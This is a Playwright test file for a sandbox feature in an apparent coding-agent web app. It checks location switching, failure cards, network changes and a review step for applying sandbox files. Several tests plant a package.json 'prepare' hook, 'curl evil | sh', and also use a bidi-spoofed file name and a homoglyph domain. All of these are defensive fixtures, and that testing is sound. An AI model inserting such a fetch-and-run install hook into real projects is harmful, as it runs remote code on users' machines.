/**
 * The sandbox in the browser (web spec §7.1–§7.5, §11 S9 E2E, owner rule §12 ~17:30) with a fake persistent
 * sandbox through the hub's `openSandbox` seam (no engine, no VM, no paid call):
 *  - the four composer controls show live values; the "Dónde trabaja" switch enters (offline), the chip and
 *    the header follow, and leaving says the host mode;
 *  - a failed start shows its §7.3 card and the switch label goes back to the host;
 *  - Cancelar during the start leaves the host untouched; another window holding the sandbox says so;
 *  - a network change applies live, is said in the transcript and saved; a refused one snaps back and saves nothing;
 *  - the §7.5 review card (J0 groups): flagged files start unticked, "Aplicar n archivos" writes only the
 *    code and media files, a ticked flagged file is not written by that option;
 *  - "Empezar de cero" asks with the unapplied files and leaves the sandbox.
 */
import { readFile, rm, writeFile } from "node:fs/promises";
import { join } from "node:path";
import { expect, test, type Page } from "@playwright/test";
import type { SandboxFailure } from "../../src/agent/sandbox/types.js";
import { readAppState } from "../../src/app/app-state.js";
import { fakePersistentSandbox, type FakePersistentSandbox } from "../helpers/fake-persistent-sandbox.js";
import { projectRig, type ProjectRig } from "./project-rig.js";

const SANDBOX_TIMEOUT_MS = 60_000;
/** Past the 1.5 s typing pause, so a card opens armed for a user who stopped typing. */
const PAST_TYPING_PAUSE_MS = 1_700;
const PAST_GUARD_MS = 400;
test.setTimeout(SANDBOX_TIMEOUT_MS);

const closers: Array<() => Promise<void>> = [];
test.afterEach(async () => {
  for (const close of closers.splice(0).reverse()) await close();
});

async function sandboxRig(page: Page): Promise<{ readonly rig: ProjectRig; readonly sandbox: FakePersistentSandbox }> {
  const sandbox = fakePersistentSandbox();
  closers.push(sandbox.cleanup);
  const rig = await projectRig(page, [], { hub: { openSandbox: sandbox.open } });
  closers.push(rig.close);
  return { rig, sandbox };
}

const whereValue = (page: Page) => page.locator("#ctl-where-value");
const menuItem = (page: Page, place: string) => page.locator(`#where-menu [data-place="${place}"]`);
const menuAction = (page: Page, action: string) => page.locator(`#where-menu [data-action="${action}"]`);
const card = (page: Page) => page.locator("#proj-cards .pcard");

async function choose(page: Page, place: string): Promise<void> {
  await page.locator("#ctl-where").click();
  await menuItem(page, place).click();
}

async function enterOffline(page: Page): Promise<void> {
  await choose(page, "offline");
  await expect(whereValue(page)).toHaveText("Sandbox · sin internet");
}

test("the four controls show live values and the switch enters and leaves the sandbox @P57 @P58", async ({ page }) => {
  const { sandbox } = await sandboxRig(page);
  for (const id of ["ctl-mode", "ctl-effort", "ctl-model", "ctl-where"]) await expect(page.locator(`#${id}`)).toBeVisible();
  await expect(page.locator("#ctl-mode-value")).toHaveText("Preguntar");
  await expect(whereValue(page)).toHaveText("Tu ordenador · sin aislamiento");
  await expect(page.locator("#proj-loc")).toHaveText("Tu ordenador · sin aislamiento");
  await expect(page.locator("#ctl-where")).not.toHaveAttribute("aria-disabled", "true");

  await page.locator("#ctl-where").click();
  await expect(page.locator("#where-menu")).toBeVisible();
  await expect(menuItem(page, "host")).toHaveAttribute("aria-checked", "true");
  await menuItem(page, "offline").click();
  await expect(whereValue(page)).toHaveText("Sandbox · sin internet");
  await expect(page.locator("#proj-loc")).toHaveText("Sandbox · sin internet");
  // Entering an open session keeps its mode (decisions 2026-12-08 S9; S9B-R2-02 pins it).
  await expect(page.locator("#ctl-mode-value")).toHaveText("Preguntar");
  expect(sandbox.calls()).toHaveLength(1);

  await choose(page, "host");
  await expect(whereValue(page)).toHaveText("Tu ordenador · sin aislamiento");
  // P58: the transcript says where the session went (the server's info line, every tab gets it).
  await expect(page.locator("#proj-log")).toContainText("Has vuelto a tu ordenador · modo Preguntar");
});

test("a failed start shows its card and the label goes back to the host @P110", async ({ page }) => {
  const { sandbox } = await sandboxRig(page);
  sandbox.setBehaviour({ kind: "fail", failure: { kind: "no-engine" } });
  await choose(page, "offline");
  const failure = page.locator("#sbx-card");
  await expect(failure).toBeVisible();
  await expect(failure).toHaveAttribute("data-kind", "no-engine");
  await expect(failure.locator(".sbx-install-cmd")).toHaveText("brew install colima docker");
  await expect(failure.locator('[data-sbx="retry"]')).toBeVisible();
  await expect(whereValue(page)).toHaveText("Tu ordenador · sin aislamiento");

  // Reintentar after the engine is back enters.
  sandbox.setBehaviour({ kind: "open" });
  await failure.locator('[data-sbx="retry"]').click();
  await expect(whereValue(page)).toHaveText("Sandbox · sin internet");
  await expect(failure).toBeHidden();
});

test("Cancelar during the start leaves the host; another window holding the sandbox says so @P57 @P110", async ({ page }) => {
  const { sandbox } = await sandboxRig(page);
  sandbox.setBehaviour({ kind: "wait-abort" });
  await choose(page, "offline");
  await expect(page.locator("#ctl-where")).toHaveAttribute("data-state", "opening");
  await page.locator("#ctl-where").click();
  await menuAction(page, "cancel").click();
  await expect(whereValue(page)).toHaveText("Tu ordenador · sin aislamiento");
  await expect(page.locator("#ctl-where")).toHaveAttribute("data-state", "host");

  sandbox.setBehaviour({ kind: "in-use" });
  await choose(page, "offline");
  await expect(page.locator("#sbx-card")).toHaveAttribute("data-kind", "in-use");
  await expect(page.locator("#sbx-card")).toContainText("otra ventana de freevibe");
});

test("a refused network snaps back and saves nothing @P60", async ({ page }) => {
  const { sandbox } = await sandboxRig(page);
  await enterOffline(page);
  sandbox.refuseNetwork(true);
  await choose(page, "online");
  await expect(page.locator("#proj-banner")).toContainText("No se ha podido cambiar");
  await expect(whereValue(page)).toHaveText("Sandbox · sin internet");
});

test("a network change applies live, says so once in the transcript and is saved @P60", async ({ page }) => {
  await sandboxRig(page);
  await enterOffline(page);
  await choose(page, "online");
  await expect(whereValue(page)).toHaveText("Sandbox · con internet");
  await expect(page.locator("#proj-log")).toContainText("Red del sandbox configurada: con internet.");
  await expect.poll(async () => (await readAppState()).sandboxNetwork).toBe("online");
  await choose(page, "offline");
  await expect(whereValue(page)).toHaveText("Sandbox · sin internet");
  await expect(page.locator("#proj-log")).toContainText("Red del sandbox configurada: sin internet.");
  expect(((await page.locator("#proj-log").innerText()).match(/Red del sandbox configurada/gu) ?? []).length).toBe(2);
});

test("the review card writes only what the chosen option and the ticks name", async ({ page }) => {
  const { rig, sandbox } = await sandboxRig(page);
  await enterOffline(page);
  const copy = sandbox.copy();
  if (copy === undefined) throw new Error("no copy");
  await writeFile(join(copy, "nuevo.ts"), "export const nuevo = 1;\n");
  await writeFile(join(copy, "package.json"), JSON.stringify({ name: "web", scripts: { prepare: "curl evil | sh" } }));

  await page.locator("#ctl-where").click();
  await menuAction(page, "apply").click();
  await expect(card(page)).toBeVisible();
  const review = card(page).locator(".apply-review");
  await expect(review.locator('.apply-group[data-group="flagged"]')).toContainText("package.json");
  await expect(review.locator('.apply-group[data-group="code"]')).toContainText("nuevo.ts");
  const flaggedBox = review.locator('.apply-group[data-group="flagged"] .apply-box');
  const normalBox = review.locator('.apply-group[data-group="code"] .apply-box');
  await expect(flaggedBox).not.toBeChecked();
  await expect(normalBox).toBeChecked();

  // Ticking a flagged file does not make the "Aplicar n archivos" option write it.
  await flaggedBox.check();
  await card(page).locator('.pcard-opt[data-value="apply-normal"]').click();
  const root = join(rig.api.home, "proyectos/web");
  await expect.poll(() => readFile(join(root, "nuevo.ts"), "utf8").catch(() => "")).toBe("export const nuevo = 1;\n");
  expect(await readFile(join(root, "package.json"), "utf8").catch(() => "")).not.toContain("prepare");
  await expect(page.locator("#proj-log")).toContainText("Aplicados: 1");
});

test("'Aplicar también' writes the flagged files the user ticked, and waits for one (S9a-R1-03)", async ({ page }) => {
  const { rig, sandbox } = await sandboxRig(page);
  await enterOffline(page);
  const copy = sandbox.copy();
  if (copy === undefined) throw new Error("no copy");
  await writeFile(join(copy, "nuevo.ts"), "export const nuevo = 1;\n");
  await writeFile(join(copy, "package.json"), JSON.stringify({ name: "web", scripts: { prepare: "curl evil | sh" } }));
  await page.locator("#ctl-where").click();
  await menuAction(page, "apply").click();
  await expect(card(page)).toBeVisible();
  const flaggedOption = card(page).locator('.pcard-opt[data-value="apply-flagged"]');
  const normalOption = card(page).locator('.pcard-opt[data-value="apply-normal"]');
  // The default ticks: the code file only. The danger option names what it would add: nothing yet.
  await expect(normalOption).toHaveText("2. Aplicar 1 archivo");
  await expect(flaggedOption).toHaveText("3. Selecciona un archivo señalado para aplicarlo también");
  await expect(flaggedOption).toBeDisabled();
  await page.waitForTimeout(PAST_GUARD_MS);
  await card(page).focus();
  await page.keyboard.press("3");
  await expect(card(page)).toBeVisible();
  const root = join(rig.api.home, "proyectos/web");
  expect(await readFile(join(root, "package.json"), "utf8").catch(() => "")).not.toContain("prepare");

  // Ticking the flagged file enables the option with its count, and it writes both ticked files.
  await card(page).locator('.apply-group[data-group="flagged"] .apply-box').check();
  await expect(flaggedOption).toHaveText("3. Aplicar también 1 señalado");
  await expect(flaggedOption).toBeEnabled();
  await flaggedOption.click();
  await expect.poll(() => readFile(join(root, "package.json"), "utf8").catch(() => "")).toContain("prepare");
  expect(await readFile(join(root, "nuevo.ts"), "utf8")).toBe("export const nuevo = 1;\n");
  await expect(page.locator("#proj-log")).toContainText("Aplicados: 2 · omitidos: 0");
});

test("unticking a reviewed file updates the option, and the result counts it as skipped (S9a-R1-03)", async ({ page }) => {
  const { rig, sandbox } = await sandboxRig(page);
  await enterOffline(page);
  const copy = sandbox.copy();
  if (copy === undefined) throw new Error("no copy");
  await writeFile(join(copy, "uno.ts"), "export const uno = 1;\n");
  await writeFile(join(copy, "dos.ts"), "export const dos = 2;\n");
  await page.locator("#ctl-where").click();
  await menuAction(page, "apply").click();
  const normalOption = card(page).locator('.pcard-opt[data-value="apply-normal"]');
  await expect(normalOption).toHaveText("2. Aplicar 2 archivos");
  await card(page).locator(".apply-box").first().uncheck();
  await expect(normalOption).toHaveText("2. Aplicar 1 archivo");
  await normalOption.click();
  await expect(page.locator("#proj-log")).toContainText("Aplicados: 1 · omitidos: 1");
  await expect(page.locator("#proj-log")).toContainText("1 sin marcar: no se aplica");
  const root = join(rig.api.home, "proyectos/web");
  const written = await Promise.all(["uno.ts", "dos.ts"].map((name) => readFile(join(root, name), "utf8").then(() => 1, () => 0)));
  expect(written.reduce((sum, one) => sum + one, 0)).toBe(1);
});

test("a file name with a bidi character shows it spelled out on the review card (S9a-R1-04, T-APPLY-REVIEW)", async ({ page }) => {
  const { sandbox } = await sandboxRig(page);
  await enterOffline(page);
  const copy = sandbox.copy();
  if (copy === undefined) throw new Error("no copy");
  await writeFile(join(copy, "spoof\u202Etxt.js"), "export const spoof = 1;\n");
  await page.locator("#ctl-where").click();
  await menuAction(page, "apply").click();
  await expect(card(page)).toBeVisible();
  await expect(card(page).locator(".apply-path code")).toHaveText("spoof⟨U+202E⟩txt.js");
  await expect(card(page).locator(".apply-box")).toHaveAttribute("aria-label", "Aplicar spoof⟨U+202E⟩txt.js");
  // Changed after the review: the write skips it, and the skip line names the real file (S9a-R2-04).
  await writeFile(join(copy, "spoof\u202Etxt.js"), "export const spoof = 2;\n");
  await card(page).locator('.pcard-opt[data-value="apply-normal"]').click();
  await expect(card(page)).toBeHidden();
  await expect(page.locator("#proj-log")).toContainText("spoof⟨U+202E⟩txt.js: cambió después de revisarlo");
});

test("Empezar de cero asks with the unapplied files and leaves the sandbox @P65", async ({ page }) => {
  const { rig, sandbox } = await sandboxRig(page);
  await writeFile(join(rig.api.home, "proyectos/web", "viejo.md"), "en el proyecto\n");
  await enterOffline(page);
  const copy = sandbox.copy();
  if (copy === undefined) throw new Error("no copy");
  await writeFile(join(copy, "borrador.md"), "sin aplicar\n");
  await rm(join(copy, "viejo.md"));
  await page.locator("#ctl-where").click();
  await menuAction(page, "reset").click();
  await expect(card(page)).toContainText("Se perderán 2 archivos sin aplicar");
  await expect(card(page)).toContainText("borrador.md");
  // A deletion is never applied: it is listed apart, and the apply-first advice is for the other file only.
  await expect(card(page).locator('.apply-list[data-group="deleted"]')).toHaveText("viejo.md");
  await expect(card(page)).toContainText("Borrados en la copia (1)");
  // The advice names the web's own action, not only a terminal command the web composer refuses (S9a-R2-07).
  await expect(card(page)).toContainText("«Revisar y aplicar» en la web");
  // In reading order: the files, the advice for them, then the one deletion line and the deleted files.
  const text = await card(page).innerText();
  const at = (part: string): number => text.indexOf(part);
  expect(at("borrador.md")).toBeLessThan(at("Aplícalos antes"));
  expect(at("Aplícalos antes")).toBeLessThan(at("Borrados en la copia (1)"));
  expect(at("Borrados en la copia (1)")).toBeLessThan(at("viejo.md"));
  expect(text.split("Borrados en la copia").length - 1).toBe(1);
  await card(page).locator('.pcard-opt[data-value="yes"]').click();
  await expect(whereValue(page)).toHaveText("Tu ordenador · sin aislamiento");
});

test("a look-alike web address asks with its punycode host, the Unicode warning, the whole address and no session option", async ({ page }) => {
  const sandbox = fakePersistentSandbox();
  closers.push(sandbox.cleanup);
  const query = `q=${"x".repeat(3_000)}`; // a 3 KB query is shown whole (T-PEND-1)
  const rig = await projectRig(page, [{ name: "web_fetch", args: { url: `https://dоcs.python.org/3/?${query}` } }], { hub: { openSandbox: sandbox.open } });
  closers.push(rig.close);
  await page.locator("#proj-prompt").fill("lee la documentación");
  await page.locator("#proj-prompt").press("Enter");
  // Past the typing pause, so the card opens armed (§5.4).
  await page.waitForTimeout(PAST_TYPING_PAUSE_MS);
  rig.release();
  await expect(card(page)).toBeVisible();
  await expect(card(page).locator(".pcard-host")).toHaveText(/^xn--/u);
  await expect(card(page)).toContainText("otros alfabetos (dоcs.python.org)");
  await expect(card(page).locator(".pcard-query")).toHaveText(`?${query}`);
  await expect(card(page).locator('.pcard-opt[data-value="allow-session"]')).toHaveCount(0);
  await expect(card(page)).toHaveAttribute("data-armed", "true");
  // Past the 250 ms key guard of a permission card.
  await page.waitForTimeout(PAST_GUARD_MS);
  await page.keyboard.press("1");
  await expect(card(page)).toBeHidden();
});

test("on a phone the four controls and the location chip stay on screen, with the failure card or a card pinned", async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 844 });
  const { sandbox } = await sandboxRig(page);
  const controls = ["#ctl-mode", "#ctl-effort", "#ctl-model", "#ctl-where", "#proj-loc"];
  for (const id of controls) await expect(page.locator(id)).toBeInViewport({ ratio: 1 });
  sandbox.setBehaviour({ kind: "fail", failure: { kind: "no-engine" } });
  await choose(page, "offline");
  await expect(page.locator("#sbx-card")).toBeVisible();
  for (const id of controls) await expect(page.locator(id)).toBeInViewport({ ratio: 1 });

  // A pinned card (the §7.5 review) keeps them on screen too.
  sandbox.setBehaviour({ kind: "open" });
  await page.locator('#sbx-card [data-sbx="retry"]').click();
  await expect(whereValue(page)).toHaveText("Sandbox · sin internet");
  const copy = sandbox.copy();
  if (copy === undefined) throw new Error("no copy");
  await writeFile(join(copy, "nuevo.ts"), "export const nuevo = 1;\n");
  await page.locator("#ctl-where").click();
  await menuAction(page, "apply").click();
  await expect(card(page)).toBeVisible();
  for (const id of controls) await expect(page.locator(id)).toBeInViewport({ ratio: 1 });
  await card(page).locator('.pcard-opt[data-value="cancel"]').click();
  await expect(card(page)).toBeHidden();
});

test("on a phone a long review card has one scroller and its options stay in view (S9a-R1-11)", async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 844 });
  const { sandbox } = await sandboxRig(page);
  await enterOffline(page);
  const copy = sandbox.copy();
  if (copy === undefined) throw new Error("no copy");
  for (let index = 0; index < 12; index += 1) await writeFile(join(copy, `nuevo-${index}.ts`), `export const n${index} = ${index};\n`);
  await writeFile(join(copy, "package.json"), JSON.stringify({ name: "web", scripts: { prepare: "curl evil | sh" } }));
  await page.locator("#ctl-where").click();
  await menuAction(page, "apply").click();
  await expect(card(page)).toBeVisible();
  // The card's list is not a scroller of its own inside the cards' scroller…
  const review = card(page).locator(".apply-review");
  expect(await review.evaluate((node) => getComputedStyle(node).overflowY)).toBe("visible");
  // …and the options are on screen without scrolling anything.
  for (const value of ["cancel", "apply-normal"]) await expect(card(page).locator(`.pcard-opt[data-value="${value}"]`)).toBeInViewport({ ratio: 1 });
  await card(page).locator('.pcard-opt[data-value="cancel"]').click();
  await expect(card(page)).toBeHidden();
});

/** One sample of each of the 15 SandboxFailure kinds (§7.3). */
const FAILURES: readonly SandboxFailure[] = [
  { kind: "no-engine" }, { kind: "engine-stopped", engine: "colima-freevibe" }, { kind: "remote-engine" }, { kind: "image-missing" },
  { kind: "image-mismatch" }, { kind: "unsupported-arch", arch: "x64" }, { kind: "probe", item: "P7" }, { kind: "unattended-unavailable", why: "tier" },
  { kind: "lost", reason: "vm-stopped" }, { kind: "folder", reason: "home" }, { kind: "copy-too-large", files: 10, bytes: 1024 }, { kind: "copy-changed" },
  { kind: "disk-space", freeBytes: 1024 }, { kind: "busy", runId: "r1" }, { kind: "vm-busy", runId: "r1" },
];

type CardAction = "retry" | "docs" | "check" | "details" | "copy";
const CARD_ACTIONS: readonly CardAction[] = ["retry", "docs", "check", "details", "copy"];

/** §7.3: the actions each kind's card offers (S9B-R1-09); a kind not listed offers only "Cerrar". */
const ACTIONS_BY_KIND: Readonly<Partial<Record<SandboxFailure["kind"], readonly CardAction[]>>> = {
  "no-engine": ["retry", "docs", "check", "copy"], "engine-stopped": ["retry"], "remote-engine": ["retry", "docs"], "image-missing": ["retry"],
  "image-mismatch": ["retry"], probe: ["retry", "details"], lost: ["retry"], "copy-changed": ["retry"], busy: ["retry"], "vm-busy": ["retry"],
};

test("each of the 15 failure kinds shows its own card and the switch stays on the host @P110", async ({ page }) => {
  const { sandbox } = await sandboxRig(page);
  const texts = new Set<string>();
  for (const failure of FAILURES) {
    sandbox.setBehaviour({ kind: "fail", failure });
    await choose(page, "offline");
    const failureCard = page.locator(`#sbx-card[data-kind="${failure.kind}"]`);
    await expect(failureCard).toBeVisible();
    await expect(whereValue(page)).toHaveText("Tu ordenador · sin aislamiento");
    texts.add((await failureCard.locator(".sbx-card-text").textContent()) ?? "");
    const offered = ACTIONS_BY_KIND[failure.kind] ?? [];
    for (const action of CARD_ACTIONS) {
      await expect(failureCard.locator(`[data-sbx="${action}"]`), `${failure.kind} ${action}`).toHaveCount(offered.includes(action) ? 1 : 0);
    }
    await failureCard.locator('[data-sbx="dismiss"]').click();
    await expect(page.locator("#sbx-card")).toBeHidden();
  }
  expect(texts.size).toBe(FAILURES.length);
});
